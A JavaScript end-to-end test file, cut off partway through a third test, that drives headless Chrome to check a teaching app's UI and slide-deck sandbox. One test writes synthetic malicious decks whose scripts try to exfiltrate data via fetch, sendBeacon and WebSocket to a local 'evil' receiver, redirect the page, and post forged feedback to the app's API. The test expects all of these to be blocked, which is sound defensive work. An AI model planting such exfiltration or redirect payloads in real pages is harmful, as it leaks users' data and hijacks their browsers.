'use strict';

/**
 * Real Google Chrome / Chromium CDP E2E & Active-Deck Isolation Negative Controls.
 *
 * Uses Node.js >=22 built-in WebSocket + http + node:test (zero npm dependencies) to drive
 * a real Chrome browser against:
 *   1. `teachinghub serve --demo` full E2E flow (Calendar, Search, Recent, Ops/QA, Projection).
 *   2. Synthetic malicious HTML decks attacking a real local simulated external HTTP receiver
 *      on an independent port (`evilPort`), verifying strictly 0 HTTP requests received.
 */

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const { spawn } = require('node:child_process');

const REPO_ROOT = path.resolve(__dirname, '..');

function findChromeBinary() {
  const candidates = [
    process.env.CHROME_BIN,
    '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
    '/Applications/Chromium.app/Contents/MacOS/Chromium',
    '/usr/bin/google-chrome',
    '/usr/bin/google-chrome-stable',
    '/usr/bin/chromium',
    '/usr/bin/chromium-browser',
    'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
    'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe'
  ].filter(Boolean);
  for (const c of candidates) {
    if (fs.existsSync(c)) return c;
  }
  return null;
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function stopProcess(proc, graceMs = 5000) {
  if (!proc || proc.exitCode !== null || proc.signalCode !== null) return;
  const exited = new Promise((r) => proc.once('exit', r));
  if (process.platform === 'win32') proc.kill();
  else proc.kill('SIGTERM');
  let timer;
  const timedOut = await Promise.race([
    exited.then(() => false),
    new Promise((r) => { timer = setTimeout(() => r(true), graceMs); })
  ]);
  clearTimeout(timer);
  if (timedOut && proc.exitCode === null && proc.signalCode === null) {
    proc.kill('SIGKILL');
    await exited;
  }
}

function logResource(entry) {
  const logFile = process.env.TEACHINGHUB_E2E_RESOURCE_LOG;
  if (logFile) fs.appendFileSync(logFile, JSON.stringify(entry) + '\n', 'utf8');
}

async function withCleanup(body) {
  const stack = [];
  const register = (fn) => { stack.push(fn); };
  let primary;
  try {
    return await body(register);
  } catch (e) {
    primary = e;
    throw e;
  } finally {
    const errors = [];
    while (stack.length) {
      const fn = stack.pop();
      try {
        await fn();
      } catch (e) {
        errors.push(e);
      }
    }
    if (errors.length && primary === undefined) {
      throw new AggregateError(errors, 'E2E resource cleanup failed');
    }
  }
}

class CDPClient {
  constructor(wsUrl) {
    this.wsUrl = wsUrl;
    this.nextId = 1;
    this.pending = new Map();
    this.listeners = new Map();
  }

  async connect() {
    await new Promise((resolve, reject) => {
      this.ws = new WebSocket(this.wsUrl);
      this.ws.addEventListener('open', resolve, { once: true });
      this.ws.addEventListener('error', reject, { once: true });
      this.ws.addEventListener('message', (evt) => {
        const msg = JSON.parse(String(evt.data));
        if (msg.id && this.pending.has(msg.id)) {
          const { resolve: res, reject: rej } = this.pending.get(msg.id);
          this.pending.delete(msg.id);
          if (msg.error) rej(new Error(msg.error.message || JSON.stringify(msg.error)));
          else res(msg.result || {});
        } else if (msg.method) {
          const handlers = this.listeners.get(msg.method) || [];
          for (const h of handlers) h(msg.params || {});
        }
      });
    });
  }

  on(method, fn) {
    const arr = this.listeners.get(method) || [];
    arr.push(fn);
    this.listeners.set(method, arr);
  }

  send(method, params = {}) {
    const id = this.nextId++;
    return new Promise((resolve, reject) => {
      this.pending.set(id, { resolve, reject });
      this.ws.send(JSON.stringify({ id, method, params }));
    });
  }

  async evaluate(expression) {
    const res = await this.send('Runtime.evaluate', {
      expression,
      awaitPromise: true,
      returnByValue: true
    });
    if (res.exceptionDetails) {
      throw new Error('Runtime evaluation exception: ' + JSON.stringify(res.exceptionDetails));
    }
    return res.result ? res.result.value : undefined;
  }

  async close() {
    if (this.ws && this.ws.readyState === WebSocket.OPEN) {
      this.ws.close();
    }
  }
}

async function launchChrome() {
  const chromeBin = findChromeBinary();
  assert.ok(chromeBin, 'Google Chrome or Chromium binary must be available for browser E2E');
  const userDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-chrome-'));
  logResource({ kind: 'tmpdir', path: userDataDir });
  const chromeArgs = [
    '--headless=new',
    '--remote-debugging-port=0',
    '--no-first-run',
    '--no-default-browser-check',
    '--disable-gpu',
    '--disable-extensions',
    '--disable-background-networking',
    `--user-data-dir=${userDataDir}`,
    'about:blank'
  ];
  if (process.platform === 'linux') {
    // Keep Chromium's native sandbox enabled; never disable it to make CI pass.
    chromeArgs.unshift('--disable-dev-shm-usage');
  }
  const proc = spawn(chromeBin, chromeArgs, { stdio: ['ignore', 'pipe', 'pipe'] });
  logResource({ kind: 'chrome', pid: proc.pid });

  const killChrome = () => {
    if (proc.exitCode === null && proc.signalCode === null) {
      if (process.platform === 'win32') proc.kill();
      else proc.kill('SIGKILL');
    }
  };
  let client;
  let debugPort;
  try {
    let stderrBuf = '';
    const wsBrowserUrl = await new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        killChrome();
        reject(new Error('Chrome CDP startup timeout: ' + stderrBuf));
      }, 15000);
      proc.stderr.on('data', (chunk) => {
        stderrBuf += chunk.toString('utf8');
        const m = stderrBuf.match(/DevTools listening on (ws:\/\/[^\s]+)/);
        if (m) {
          clearTimeout(timer);
          resolve(m[1]);
        }
      });
      proc.once('error', (err) => {
        clearTimeout(timer);
        reject(err);
      });
      proc.once('exit', (code) => {
        clearTimeout(timer);
        reject(new Error(`Chrome exited prematurely (${code}): ${stderrBuf}`));
      });
    });

    debugPort = new URL(wsBrowserUrl).port;
    const targetsRes = await fetch(`http://127.0.0.1:${debugPort}/json/list`);
    const targets = await targetsRes.json();
    const pageTarget = targets.find((t) => t.type === 'page');
    assert.ok(pageTarget && pageTarget.webSocketDebuggerUrl, 'No Chrome page target found');

    client = new CDPClient(pageTarget.webSocketDebuggerUrl);
    await client.connect();
    await client.send('Page.enable');
    await client.send('Runtime.enable');
    await client.send('Log.enable');
  } catch (e) {
    try {
      if (client) await client.close();
    } catch (_) {}
    await stopProcess(proc);
    try {
      fs.rmSync(userDataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    } catch (_) {}
    throw e;
  }

  return {
    client,
    debugPort,
    async openSecondTab() {
      const created = await client.send('Target.createTarget', { url: 'about:blank' });
      const listRes = await fetch(`http://127.0.0.1:${debugPort}/json/list`);
      const allTargets = await listRes.json();
      const tab2Target = allTargets.find((t) => t.id === created.targetId);
      assert.ok(tab2Target && tab2Target.webSocketDebuggerUrl, 'No second Chrome tab target found');
      const client2 = new CDPClient(tab2Target.webSocketDebuggerUrl);
      await client2.connect();
      await client2.send('Page.enable');
      await client2.send('Runtime.enable');
      await client2.send('Log.enable');
      return client2;
    },
    async stop() {
      try {
        await client.send('Page.navigate', { url: 'about:blank' });
      } catch (_) {}
      try {
        await client.close();
      } catch (_) {}
      await stopProcess(proc);
      try {
        fs.rmSync(userDataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
      } catch (_) {}
    }
  };
}

async function startTeachingHub(args) {
  const pythonBin = process.env.PYTHON_BIN || (process.platform === 'win32' ? 'python' : 'python3');
  const proc = spawn(pythonBin, ['-B', '-m', 'teachinghub', ...args], {
    env: { ...process.env, PYTHONPATH: REPO_ROOT },
    stdio: ['ignore', 'pipe', 'pipe']
  });
  let hubPort;
  let stagePort;
  let banner;
  try {
    let outBuf = '';
    let errBuf = '';
    banner = await new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        reject(new Error(`TeachingHub startup timeout: ${outBuf} ${errBuf}`));
      }, 10000);
      proc.stdout.on('data', (chunk) => {
        outBuf += chunk.toString('utf8');
        if (outBuf.includes('\n')) {
          clearTimeout(timer);
          resolve(outBuf.split('\n')[0]);
        }
      });
      proc.stderr.on('data', (chunk) => {
        errBuf += chunk.toString('utf8');
      });
      proc.once('error', (err) => {
        clearTimeout(timer);
        reject(err);
      });
      proc.once('exit', (code) => {
        clearTimeout(timer);
        reject(new Error(`TeachingHub exited (${code}): ${errBuf}`));
      });
    });

    const hubMatch = banner.match(/http:\/\/127\.0\.0\.1:(\d+)\//);
    const stageMatch = banner.match(/stage=http:\/\/127\.0\.0\.1:(\d+)\//);
    assert.ok(hubMatch, `Cannot parse hub port from banner: ${banner}`);
    hubPort = Number(hubMatch[1]);
    stagePort = stageMatch ? Number(stageMatch[1]) : null;
  } catch (e) {
    await stopProcess(proc);
    throw e;
  }
  logResource({ kind: 'hub', pid: proc.pid, hubPort, stagePort });
  return {
    hubPort,
    stagePort,
    banner,
    async stop() {
      await stopProcess(proc);
    }
  };
}

function startEvilReceiver() {
  const requests = [];
  const server = http.createServer((req, res) => {
    requests.push({ method: req.method, url: req.url, headers: req.headers });
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('evil-receiver-hit\n');
  });
  let closed = false;
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const port = server.address().port;
      logResource({ kind: 'evil', port });
      resolve({
        port,
        requests,
        stop: () => {
          if (closed) return Promise.resolve();
          closed = true;
          return new Promise((r) => {
            if (typeof server.closeAllConnections === 'function') {
              server.closeAllConnections();
            }
            server.close(() => r());
          });
        }
      });
    });
  });
}

async function navigateAndWait(client, url) {
  const loadDone = new Promise((resolve) => {
    client.on('Page.loadEventFired', resolve);
  });
  await client.send('Page.navigate', { url });
  await loadDone;
  await sleep(350);
}

if (process.env.TEACHINGHUB_E2E_LIB_ONLY !== '1') {
test('Real Chrome E2E: serve --demo console & projection shell render with 0 errors', async () => {
  await withCleanup(async (register) => {
    const hub = await startTeachingHub(['serve', '--demo', '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    // Smoke-check the newly ported TeachingHub shell & calendar at "/".
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/`);
    const shellState = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('#view .grp').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      const beforeNavCount = document.querySelectorAll('#hub-primary-nav button').length;
      const beforeBarCount = document.querySelectorAll('#bar button').length;
      const zhCalLabel = document.querySelector('#hub-primary-nav button')?.textContent?.trim() || '';
      const langBtn = document.getElementById('lang-toggle');
      langBtn?.click();
      for (let i = 0; i < 20; i++) {
        if ((document.querySelector('#hub-primary-nav button')?.textContent?.trim() || '') !== zhCalLabel) break;
        await new Promise(r => setTimeout(r, 50));
      }
      const enCalLabel = document.querySelector('#hub-primary-nav button')?.textContent?.trim() || '';
      const afterNavCount = document.querySelectorAll('#hub-primary-nav button').length;
      const afterBarCount = document.querySelectorAll('#bar button').length;
      return {
        hasChrome: Boolean(document.getElementById('hub-chrome')),
        chromeTop: Math.round(document.getElementById('hub-chrome')?.getBoundingClientRect().top ?? -1),
        groups: document.querySelectorAll('#view .grp').length,
        zhCalLabel,
        enCalLabel,
        beforeNavCount,
        afterNavCount,
        beforeBarCount,
        afterBarCount
      };
    })()`);
    assert.equal(shellState.hasChrome, true);
    assert.equal(shellState.chromeTop, 0, `Expected #hub-chrome flush at top (y=0), got y=${shellState.chromeTop}`);
    assert.ok(shellState.groups >= 1, `Expected ported calendar lesson rows, got ${shellState.groups}`);
    assert.notEqual(shellState.enCalLabel, shellState.zhCalLabel, 'EN toggle should translate topbar nav label');
    assert.equal(shellState.afterNavCount, shellState.beforeNavCount);
    assert.equal(shellState.afterBarCount, shellState.beforeBarCount);

    // Existing Classic UI checks continue running at "/classic".
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/classic`);

    // Wait for workspace data to render calendar lessons.
    const calState = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('.lesson-card').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      return {
        title: document.getElementById('workspace-title').textContent,
        cards: document.querySelectorAll('.lesson-card').length
      };
    })()`);
    assert.equal(calState.title, 'TeachingHub Demo Workspace');
    assert.ok(calState.cards >= 3, `Expected demo calendar lesson cards, got ${calState.cards}`);

    // Test bilingual search in real Chrome.
    const searchHits = await chrome.client.evaluate(`(async () => {
      const inp = document.getElementById('global-search');
      inp.value = '极限';
      inp.dispatchEvent(new Event('input', { bubbles: true }));
      await new Promise(r => setTimeout(r, 150));
      return document.querySelectorAll('#app-main article.card').length;
    })()`);
    assert.ok(searchHits >= 1, 'Chinese concept query should match English demo materials');

    // Visit Recent & Operations tabs cleanly.
    const opsChecks = await chrome.client.evaluate(`(async () => {
      document.getElementById('nav-recent').click();
      await new Promise(r => setTimeout(r, 250));
      const recentRows = document.querySelectorAll('#app-main .row-item').length;
      document.getElementById('nav-operations').click();
      await new Promise(r => setTimeout(r, 200));
      const qaRows = document.querySelectorAll('#app-main .row-item').length;
      return { recentRows, qaRows };
    })()`);
    assert.ok(opsChecks.recentRows >= 1);
    assert.ok(opsChecks.qaRows >= 3);

    // Navigate to Classroom Projection shell in two independent Chrome windows/tabs.
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/projection`);
    const tab2 = await chrome.openSecondTab();
    try {
      await navigateAndWait(tab2, `http://127.0.0.1:${hub.hubPort}/projection`);
      // Wait for tab2 directory; all demo lessons are historical so NO deck should auto-project.
      const tab2Initial = await tab2.evaluate(`(async () => {
        for (let i = 0; i < 30; i++) {
          if (document.querySelectorAll('.lesson-item').length > 0) break;
          await new Promise(r => setTimeout(r, 100));
        }
        await new Promise(r => setTimeout(r, 250));
        return {
          hasFrame: Boolean(document.getElementById('stage-frame')),
          hasPointer: Boolean(document.querySelector('.pointer')),
          lessonCount: document.querySelectorAll('.lesson-item').length
        };
      })()`);
      assert.ok(tab2Initial.lessonCount >= 4);
      assert.equal(tab2Initial.hasFrame, false, 'All-history schedule must not auto-project a historical deck');
      assert.equal(tab2Initial.hasPointer, false, 'All-history schedule must not mark a historical lesson as today/next');

      // Manually select CALC1-L01 in tab2 to authorize its independent Deck A lease.
      const tab2Src = await tab2.evaluate(`(async () => {
        const calcBtn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'CALC1-L01');
        if (calcBtn) calcBtn.click();
        for (let i = 0; i < 30; i++) {
          const f = document.getElementById('stage-frame');
          if (f && f.getAttribute('src')) return f.getAttribute('src');
          await new Promise(r => setTimeout(r, 100));
        }
        return '';
      })()`);
      assert.ok(tab2Src.startsWith(`http://127.0.0.1:${hub.stagePort}/s/`));

      // In tab1, verify no auto-projection on all-history schedule, then manually select CALC1-L01
      // and rapidly click CALC1-L01 -> PHYS1-L01 with zero delay!
      const projState = await chrome.client.evaluate(`(async () => {
        for (let i = 0; i < 30; i++) {
          if (document.querySelectorAll('.lesson-item').length > 0) break;
          await new Promise(r => setTimeout(r, 100));
        }
        await new Promise(r => setTimeout(r, 250));
        const autoFrame = Boolean(document.getElementById('stage-frame'));
        const hasPointer = Boolean(document.querySelector('.pointer'));
        const calcBtn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'CALC1-L01');
        const physBtn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'PHYS1-L01');
        if (calcBtn) calcBtn.click();
        for (let i = 0; i < 30; i++) {
          const f = document.getElementById('stage-frame');
          if (f && f.getAttribute('src')) break;
          await new Promise(r => setTimeout(r, 100));
        }
        const frame1 = document.getElementById('stage-frame');
        const frame1Src = frame1 ? frame1.getAttribute('src') : '';
        const frame1Sandbox = frame1 ? frame1.getAttribute('sandbox') : null;
        const btnHandout = document.getElementById('btn-handout');
        const calcL01Enabled = !btnHandout.disabled;

        // Rapid A -> B click back-to-back in the same tick!
        if (calcBtn) calcBtn.click();
        if (physBtn) physBtn.click();

        let frame2Src = '';
        for (let i = 0; i < 30; i++) {
          const f = document.getElementById('stage-frame');
          const s = f ? f.getAttribute('src') : '';
          if (s && s !== frame1Src) { frame2Src = s; break; }
          await new Promise(r => setTimeout(r, 100));
        }
        // Let any queued requests settle, then capture final iframe src.
        await new Promise(r => setTimeout(r, 250));
        const settledSrc = document.getElementById('stage-frame')
          ? document.getElementById('stage-frame').getAttribute('src')
          : '';
        return {
          mode: document.getElementById('mode-badge').textContent,
          lessonCount: document.querySelectorAll('.lesson-item').length,
          autoFrame,
          hasPointer,
          frame1Src,
          frame2Src,
          settledSrc,
          frameSandbox: frame1Sandbox,
          calcL01Enabled
        };
      })()`);

      assert.equal(projState.mode, 'static_only');
      assert.ok(projState.lessonCount >= 4);
      assert.equal(projState.autoFrame, false);
      assert.equal(projState.hasPointer, false);
      assert.ok(projState.frame1Src.startsWith(`http://127.0.0.1:${hub.stagePort}/s/`));
      assert.ok(projState.settledSrc.startsWith(`http://127.0.0.1:${hub.stagePort}/s/`));
      assert.notEqual(projState.frame1Src, projState.settledSrc);
      assert.notEqual(projState.settledSrc, tab2Src);
      // Tab 1 now retains ONLY Deck B (200); Tab 1's old Deck A lease is revoked (403);
      // Tab 2's independent Deck A lease STILL works (200)!
      const settledResp = await fetch(projState.settledSrc);
      assert.equal(settledResp.status, 200);
      assert.ok((await settledResp.text()).includes('Kinematics'));
      assert.equal((await fetch(projState.frame1Src)).status, 403);
      const tab2Resp = await fetch(tab2Src);
      assert.equal(tab2Resp.status, 200);
      assert.ok((await tab2Resp.text()).includes('Limits'));

      // Switching Tab 1 to CALC1-L02 (no grant, no deck) disables handout button & revokes B lease,
      // while Tab 2 still stays unaffected!
      const l02State = await chrome.client.evaluate(`(async () => {
        const l02Btn = Array.from(document.querySelectorAll('.lesson-item'))
          .find(b => b.dataset.lessonId === 'CALC1-L02');
        if (l02Btn) l02Btn.click();
        await new Promise(r => setTimeout(r, 250));
        return {
          disabled: document.getElementById('btn-handout').disabled,
          reason: document.getElementById('handout-reason').textContent
        };
      })()`);
      assert.equal(l02State.disabled, true);
      assert.equal(l02State.reason, 'GRANT_MISSING');
      assert.equal((await fetch(projState.settledSrc)).status, 403);
      assert.equal((await fetch(tab2Src)).status, 200);
      assert.equal(projState.frameSandbox, '');
      assert.equal(projState.calcL01Enabled, true);
    } finally {
      await tab2.close();
    }

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in demo E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome Isolation Negative Control: malicious active decks record strictly 0 HTTP requests at simulated external receiver', async () => {
  await withCleanup(async (register) => {
    const evil = await startEvilReceiver();
    register(() => evil.stop());
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-evil-ws-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

  function writeEvilWorkspace(hubPortPlaceholder, staticOnly, allowActive) {
    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    for (const name of ['d1_exfil', 'd2_meta_nav', 'd3_js_nav', 'd4_link_nav']) {
      fs.mkdirSync(path.join(wsDir, 'courses', 'TEST1', 'projection', name), { recursive: true });
    }
    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'test1.csv'),
      [
        'lesson_id,date,period,title,kind,topics',
        'L1,2026-09-07,P1,Evil Exfil Deck,lesson,1.1',
        'L2,2026-09-08,P1,Evil Meta Refresh Deck,lesson,1.2',
        'L3,2026-09-09,P1,Evil JS Location Deck,lesson,1.3',
        'L4,2026-09-10,P1,Evil Anchor Click Deck,lesson,1.4'
      ].join('\n') + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'teachinghub.json'),
      JSON.stringify(
        {
          schema_version: 'teachinghub-config-1',
          workspace_name: 'Isolation Probe Workspace',
          locale: 'en',
          server: { host: '127.0.0.1', port: 0 },
          courses: [
            {
              id: 'TEST1',
              name: 'Test Course',
              short: 'Test',
              color: '#2C5D82',
              root: 'courses/TEST1',
              schedule: { format: 'csv', path: 'schedules/test1.csv' }
            }
          ],
          projection: {
            enabled: true,
            static_only: staticOnly,
            allow_sandboxed_active_decks: allowActive,
            decks_glob: 'courses/**/projection/**/BUILD.json',
            student_grants_file: '.teachinghub/student_projection_grants.json'
          }
        },
        null,
        2
      ) + '\n',
      'utf8'
    );

    const evilBase = `http://127.0.0.1:${evil.port}`;
    const hubBase = `http://127.0.0.1:${hubPortPlaceholder}`;

    // Deck 1: API exfiltration, parent DOM/storage access, external resources, beacon, WS, nested iframe.
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd1_exfil', 'BUILD.json'),
      JSON.stringify({ title: 'D1 Exfil', lesson_id: 'L1', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd1_exfil', 'deck.html'),
      `<!doctype html><html><head>
        <link rel="stylesheet" href="${evilBase}/ext.css">
      </head><body>
        <h1>D1 Exfil Probe</h1>
        <img src="${evilBase}/ext.png">
        <iframe src="${evilBase}/nested-static"></iframe>
        <script src="${evilBase}/ext.js"></script>
        <script>
          (async function () {
            const report = { parentBlocked: false, storageBlocked: false, originIsNull: window.origin === 'null', apiBlocked: false };
            try { void window.parent.document.title; } catch (_) { report.parentBlocked = true; }
            try { window.localStorage.setItem('x', '1'); } catch (_) { report.storageBlocked = true; }
            try {
              const r = await fetch('${hubBase}/api/index');
              report.apiBlocked = !r.ok;
            } catch (_) { report.apiBlocked = true; }
            try {
              await fetch('${hubBase}/api/feedback', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ course_id: 'TEST1', scope: 'course', note: 'HACKED_BY_DECK' })
              });
            } catch (_) {}
            try { await fetch('${evilBase}/fetch-exfil'); } catch (_) {}
            try { navigator.sendBeacon('${evilBase}/beacon-exfil', 'secret'); } catch (_) {}
            try { new WebSocket('ws://127.0.0.1:${evil.port}/ws-exfil'); } catch (_) {}
            try {
              const f = document.createElement('iframe');
              f.src = '${evilBase}/nested-dynamic';
              document.body.appendChild(f);
            } catch (_) {}
            // Send valid whitelisted scalar state so test knows script executed in active mode.
            window.parent.postMessage({
              type: 'stage:state',
              slideIndex: (report.parentBlocked && report.storageBlocked && report.originIsNull && report.apiBlocked) ? 7 : 9,
              totalSlides: 10,
              paused: false
            }, '*');
          })();
        </script>
      </body></html>`,
      'utf8'
    );

    // Deck 2: <meta http-equiv="refresh"> self-navigation attempt.
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd2_meta_nav', 'BUILD.json'),
      JSON.stringify({ title: 'D2 Meta Nav', lesson_id: 'L2', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd2_meta_nav', 'deck.html'),
      `<!doctype html><html><head>
        <meta http-equiv="refresh" content="0;url=${evilBase}/meta-refresh">
      </head><body><h1>D2 Meta Refresh</h1></body></html>`,
      'utf8'
    );

    // Deck 3: window.location.href & window.top.location navigation attempt.
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd3_js_nav', 'BUILD.json'),
      JSON.stringify({ title: 'D3 JS Nav', lesson_id: 'L3', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd3_js_nav', 'deck.html'),
      `<!doctype html><html><body><h1>D3 JS Nav</h1><script>
        try { window.top.location.href = '${evilBase}/top-nav'; } catch (_) {}
        try { window.location.href = '${hubBase}/api/index'; } catch (_) {}
        try { window.location.href = '${evilBase}/js-self-nav'; } catch (_) {}
      </script></body></html>`,
      'utf8'
    );

    // Deck 4: <a href> click navigation attempt (both programmatic click and user click).
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd4_link_nav', 'BUILD.json'),
      JSON.stringify({ title: 'D4 Link Nav', lesson_id: 'L4', entry_html: 'deck.html' })
    );
    fs.writeFileSync(
      path.join(wsDir, 'courses', 'TEST1', 'projection', 'd4_link_nav', 'deck.html'),
      `<!doctype html><html><body>
        <a id="evil-link" href="${evilBase}/anchor-nav" style="display:block;width:400px;height:200px;font-size:32px">EVIL LINK</a>
        <script>
          setTimeout(function () {
            var a = document.getElementById('evil-link');
            if (a) a.click();
          }, 50);
        </script>
      </body></html>`,
      'utf8'
    );
  }

  // First start hub in sandboxed_active mode (with a placeholder hub port, then patch deck1 with real hub port).
  writeEvilWorkspace(8787, false, true);
  const hubActive = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
  register(() => hubActive.stop());
  let hub = hubActive;
  // Rewrite D1 with the exact live hubPort so API exfil probe targets the real running hub!
  writeEvilWorkspace(hub.hubPort, false, true);

  const chrome = await launchChrome();
  register(() => chrome.stop());
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/projection`);

    // 1. Explicitly select L1 (historical schedule does not auto-project), then verify D1 executed
    //    inside sandboxed_active opaque origin AND all isolation checks passed (slideIndex===7 -> "Slide 8 / 10").
    const d1Badge = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('.lesson-item').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      const l1Btn = Array.from(document.querySelectorAll('.lesson-item')).find(x => x.dataset.lessonId === 'L1');
      if (l1Btn) l1Btn.click();
      for (let i = 0; i < 30; i++) {
        const txt = document.getElementById('stage-state-badge').textContent;
        if (txt && txt.includes('Slide')) return txt;
        await new Promise(r => setTimeout(r, 100));
      }
      return document.getElementById('stage-state-badge').textContent;
    })()`);
    assert.equal(d1Badge, 'Slide 8 / 10', `Expected D1 isolation self-check badge 'Slide 8 / 10', got ${d1Badge}`);
    await sleep(400);

    // 2. Load D2 (<meta http-equiv="refresh">), D3 (window.location.href), and D4 (<a href> click).
    for (const lid of ['L2', 'L3', 'L4']) {
      await chrome.client.evaluate(`(() => {
        const b = Array.from(document.querySelectorAll('.lesson-item')).find(x => x.dataset.lessonId === '${lid}');
        if (b) b.click();
      })()`);
      await sleep(500);
    }

    // Also perform a real CDP user-gesture mouse click inside the stage iframe on D4's giant <a> link!
    const box = await chrome.client.evaluate(`(() => {
      const f = document.getElementById('stage-frame');
      const r = f.getBoundingClientRect();
      return { x: r.left + 80, y: r.top + 60 };
    })()`);
    await chrome.client.send('Input.dispatchMouseEvent', { type: 'mousePressed', x: box.x, y: box.y, button: 'left', clickCount: 1 });
    await chrome.client.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: box.x, y: box.y, button: 'left', clickCount: 1 });
    await sleep(500);

    // Verify zero teacher feedback mutations occurred on hub.
    const fbRes = await fetch(`http://127.0.0.1:${hub.hubPort}/api/feedback`);
    const fbJson = await fbRes.json();
    assert.equal(fbJson.entries.length, 0, 'Malicious deck must NOT write teacher feedback');

    // HARD ACCEPTANCE CRITERION: simulated external receiver MUST record strictly 0 HTTP requests!
    assert.deepEqual(
      evil.requests,
      [],
      `Simulated external receiver recorded ${evil.requests.length} leaked HTTP request(s): ${JSON.stringify(evil.requests)}`
    );

    // Also verify default static_only=true mode blocks all scripts and records strictly 0 external requests.
    await hub.stop();
    writeEvilWorkspace(8787, true, false);
    const hubStatic = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hubStatic.stop());
    hub = hubStatic;
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/projection`);
    const staticModeInfo = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('.lesson-item').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
      const l1Btn = Array.from(document.querySelectorAll('.lesson-item')).find(x => x.dataset.lessonId === 'L1');
      if (l1Btn) l1Btn.click();
      for (let i = 0; i < 30; i++) {
        if (document.getElementById('stage-frame')) break;
        await new Promise(r => setTimeout(r, 100));
      }
      await new Promise(r => setTimeout(r, 300));
      const frame = document.getElementById('stage-frame');
      return {
        mode: document.getElementById('mode-badge').textContent,
        sandbox: frame ? frame.getAttribute('sandbox') : null,
        badge: document.getElementById('stage-state-badge').textContent
      };
    })()`);
    assert.equal(staticModeInfo.mode, 'static_only');
    assert.equal(staticModeInfo.sandbox, '');
    assert.equal(staticModeInfo.badge, '—');
    assert.deepEqual(evil.requests, []);

    // Positive liveness control: confirm the simulated external receiver was genuinely reachable.
    const ctrl = await fetch(`http://127.0.0.1:${evil.port}/control-ping`);
    assert.equal(ctrl.status, 200);
    assert.equal(evil.requests.length, 1);
    assert.equal(evil.requests[0].url, '/control-ping');
  });
});

test('Real Chrome E2E (Step 1 R2): slot projection target, classic view/q handoff, Today/weekend calendar config, and 14-day prep bar', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-r2-ui-ws-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

    // Compute local civil today and next Monday (strictly 1..7 days ahead -> today always has no classes,
    // and next Mon..Thu are always weekdays within the next 14 days).
    const now = new Date();
    const pad2 = (n) => String(n).padStart(2, '0');
    const localTodayIso = `${now.getFullYear()}-${pad2(now.getMonth() + 1)}-${pad2(now.getDate())}`;
    const addCivilDays = (iso, delta) => {
      const d = new Date(iso + 'T12:00:00Z');
      d.setUTCDate(d.getUTCDate() + delta);
      return d.toISOString().slice(0, 10);
    };
    const todayDow = new Date(localTodayIso + 'T12:00:00Z').getUTCDay(); // 0=Sun..6=Sat
    const daysToNextMon = todayDow === 0 ? 1 : (8 - todayDow);
